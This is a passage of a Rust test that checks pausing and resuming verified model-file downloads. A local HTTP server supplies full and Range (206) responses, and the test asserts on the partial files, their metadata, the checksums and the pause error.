    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("prod-active-pause.gguf");
    let part_path = partial_download_path(&dest);
    let meta_path = partial_download_meta_path(&dest);
    let spec = VerifiedDownloadSpec {
        id: SHIPPED_BOOT_MODEL_ID.to_string(),
        file_name: "prod-active-pause.gguf".to_string(),
        url: format!("http://{addr}/prod-active-pause.gguf"),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };

    let pauser = tokio::spawn(async move {
        let _ = burst_sent_rx.await;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        loop {
            let ready = active_production_download_control()
                .is_some_and(|c| c.downloaded_bytes() >= first_burst_len as u64)
                && active_production_download_count() == 1;
            if ready || std::time::Instant::now() >= deadline {
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
        let signaled = request_pause_active_downloads();
        assert!(
            signaled >= 1,
            "request_pause_active_downloads must signal the in-flight production download"
        );
    });

    let err = download_verified_model_file(dir.path(), &dest, &spec)
        .await
        .expect_err("production download must return DownloadPausedError on cooperative pause");
    pauser.await.unwrap();

    let paused_err = err
        .downcast_ref::<DownloadPausedError>()
        .unwrap_or_else(|| panic!("expected typed DownloadPausedError, got: {err:#}"));
    assert_eq!(paused_err.persisted_bytes, first_burst_len as u64);
    assert_eq!(paused_err.expected_bytes, Some(total_len as u64));
    assert_eq!(paused_err.partial_path, part_path);
    assert_eq!(paused_err.meta_path, meta_path);

    let display_msg = paused_err.to_string();
    assert!(
        display_msg.contains(&first_burst_len.to_string())
            && display_msg.contains(&total_len.to_string())
            && display_msg.contains(&part_path.display().to_string())
            && display_msg.contains("Re-run the same command to resume from verified byte offset"),
        "unexpected DownloadPausedError Display message: {display_msg}"
    );

    assert!(
        !dest.exists(),
        "dest must not exist while download is paused"
    );
    assert_eq!(
        std::fs::read(&part_path).unwrap(),
        &payload[..first_burst_len]
    );
    let saved_meta: PartialDownloadMetadata =
        serde_json::from_slice(&std::fs::read(&meta_path).unwrap()).unwrap();
    assert_eq!(
        saved_meta.schema_version,
        PARTIAL_DOWNLOAD_META_SCHEMA_VERSION
    );
    assert_eq!(saved_meta.persisted_bytes, first_burst_len as u64);
    assert_eq!(
        saved_meta.prefix_sha256,
        format!("{:x}", Sha256::digest(&payload[..first_burst_len]))
    );

    // Second call to `download_verified_model_file` resumes via HTTP 206 Range and completes atomically!
    download_verified_model_file(dir.path(), &dest, &spec)
        .await
        .expect("second production download_verified_model_file call must resume via HTTP 206");
    assert_eq!(std::fs::read(&dest).unwrap(), payload);
    assert_eq!(sha256_file(&dest).unwrap(), expected_sha);
    assert!(!part_path.exists(), ".part must be promoted to dest");
    assert!(!meta_path.exists(), ".part.meta.json must be unlinked");
    assert_eq!(
        *seen_ranges.lock().unwrap(),
        vec![None, Some(first_burst_len)]
    );
    server.abort();

    // =========================================================================
    // 2. Production `download_model_spec_with_options` paused via
    //    `with_ambient_download_control` and resumed on second call via HTTP 206,
    //    PLUS verification that pre-latched dirty `shutdown_reason` does NOT
    //    spuriously pause while mid-download `request_shutdown()` DOES pause!
    // =========================================================================
    let listener2 = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr2 = listener2.local_addr().unwrap();
    let seen_ranges2 = std::sync::Arc::new(std::sync::Mutex::new(Vec::<Option<usize>>::new()));
    let seen_ranges2_srv = std::sync::Arc::clone(&seen_ranges2);
    let srv_payload2 = payload.clone();

    let server2 = tokio::spawn(async move {
        for _ in 0..3 {
            let Ok((mut stream, _)) = listener2.accept().await else {
                break;
            };
            let raw_req = read_http_request_headers(&mut stream).await;
            let range_start = parse_range_start_from_http_request(&raw_req);
            seen_ranges2_srv.lock().unwrap().push(range_start);

            match range_start {
                None => {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nAccept-Ranges: bytes\r\nETag: \"spec-v1\"\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        srv_payload2.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    for chunk in srv_payload2.chunks(4096) {
                        if stream.write_all(chunk).await.is_err() {
                            break;
                        }
                        let _ = stream.flush().await;
                        tokio::time::sleep(std::time::Duration::from_millis(2)).await;
                    }
                }
                Some(offset) => {
                    let slice = &srv_payload2[offset..];
                    let hdr = format!(
                        "HTTP/1.1 206 Partial Content\r\nAccept-Ranges: bytes\r\nETag: \"spec-v1\"\r\nContent-Range: bytes {}-{}/{}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        offset,
                        srv_payload2.len() - 1,
                        srv_payload2.len(),
                        slice.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    let _ = stream.write_all(slice).await;
                    let _ = stream.flush().await;
                }
            }
        }
    });

    let leaked_url: &'static str =
        Box::leak(format!("http://{addr2}/ambient-spec.gguf").into_boxed_str());
    let leaked_sha: &'static str = Box::leak(expected_sha.clone().into_boxed_str());
    let boot_spec = BootModelSpec {
        id: SHIPPED_BOOT_MODEL_ID,
        file_name: "ambient-spec.gguf",
        url: leaked_url,
        sha256: leaked_sha,
        size_bytes: total_len as u64,
        description: "Test production download_model_spec_with_options pause & resume",
    };
    let dest2 = dir.path().join("ambient-spec.gguf");
    let part2 = partial_download_path(&dest2);
    let meta2 = partial_download_meta_path(&dest2);

    let ambient_pause_ctrl = DownloadControl::new().with_pause_after_bytes(32 * 1024);
    let err2 = with_ambient_download_control(
        ambient_pause_ctrl,
        download_model_spec_with_options(dir.path(), &dest2, &boot_spec, false, None),
    )
    .await
    .expect_err("ambient pause_after_bytes must pause download_model_spec_with_options");
    let paused2 = err2
        .downcast_ref::<DownloadPausedError>()
        .expect("must return DownloadPausedError");
    let persisted2 = paused2.persisted_bytes;
    assert!(
        persisted2 >= 32 * 1024 && persisted2 < total_len as u64,
        "expected pause in [32768, {total_len}), got {persisted2}"
    );
    assert!(!dest2.exists());
    assert!(part2.is_file());
    assert!(meta2.is_file());

    // Pre-latching `request_shutdown()` BEFORE calling `download_model_spec_with_options`
    // must NOT spuriously pause the resume (dirty global process state guard)!
    crate::request_shutdown();
    let resume_probe_ctrl = DownloadControl::new();
    with_ambient_download_control(
        resume_probe_ctrl.clone(),
        download_model_spec_with_options(dir.path(), &dest2, &boot_spec, false, None),
    )
    .await
    .expect("second download_model_spec_with_options call must resume via HTTP 206 even if shutdown was pre-latched");
    crate::reset_shutdown_for_test();

    assert_eq!(resume_probe_ctrl.resumed_from_bytes(), persisted2);
    assert_eq!(std::fs::read(&dest2).unwrap(), payload);
    assert_eq!(sha256_file(&dest2).unwrap(), expected_sha);
    assert!(!part2.exists());
    assert!(!meta2.exists());
    assert_eq!(
        *seen_ranges2.lock().unwrap(),
        vec![None, Some(persisted2 as usize)]
    );
    server2.abort();
}
